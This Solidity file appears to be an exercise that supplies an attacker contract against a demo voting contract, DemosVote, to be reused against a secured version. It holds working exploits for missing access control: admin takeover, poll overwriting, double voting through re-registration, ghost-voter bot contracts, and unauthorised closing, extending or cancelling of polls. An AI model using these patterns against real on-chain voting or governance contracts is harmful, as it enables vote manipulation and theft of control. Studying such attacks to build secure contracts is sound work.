// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

// Only the functions the attacks need. The same attacker will be reused
// against the secure version, so the function names must not change.
interface IDemosVote {
    function creerScrutin(string memory, string[] memory, uint) external;
    function cloturerScrutin() external;
    function prolongerVote(uint) external;
    function inscrireElecteur(address) external;
    function desinscrireElecteur(address) external;
    function voter(uint) external;
    function modifierAdministrateur(address) external;
    function annulerScrutin() external;
}

// A ghost voter: a contract that votes from its own address.
contract Bot {
    IDemosVote public cible;
    constructor(IDemosVote c) { cible = c; }
    function voter(uint o) external { cible.voter(o); }
}

contract DemosVote_Attaquant {
    IDemosVote public cible;
    constructor(address c) { cible = IDemosVote(c); }

    // F1: take over the admin role
    function attaqueAdmin() external {
        cible.modifierAdministrateur(address(this));
    }

    // F2: overwrite a running poll (erases the visible results)
    function attaqueEcraser() external {
        string[] memory o = new string[](2);
        o[0] = "A";
        o[1] = "B";
        cible.creerScrutin("Question truquee", o, 1);
    }

    // F3: double vote with ONE address (register, vote, re-register, vote)
    function attaqueDoubleVote(uint o) external {
        cible.inscrireElecteur(address(this));
        cible.voter(o);
        cible.inscrireElecteur(address(this)); // resets aVote to false
        cible.voter(o);
    }

    // F3: ghost voters
    function attaqueFantomes(uint o, uint n) external {
        for (uint i = 0; i < n; i++) {
            Bot b = new Bot(IDemosVote(address(cible)));
            cible.inscrireElecteur(address(b));
            b.voter(o);
        }
    }

    // F4: delete a voter (also works after they voted)
    function attaqueDesinscrire(address v) external {
        cible.desinscrireElecteur(v);
    }

    // F5: extend the deadline
    function attaqueProlonger() external {
        cible.prolongerVote(100000);
    }

    // F6: close the poll early
    function attaqueCloture() external {
        cible.cloturerScrutin();
    }

    // F7: cancel the poll
    function attaqueAnnuler() external {
        cible.annulerScrutin();
    }
}
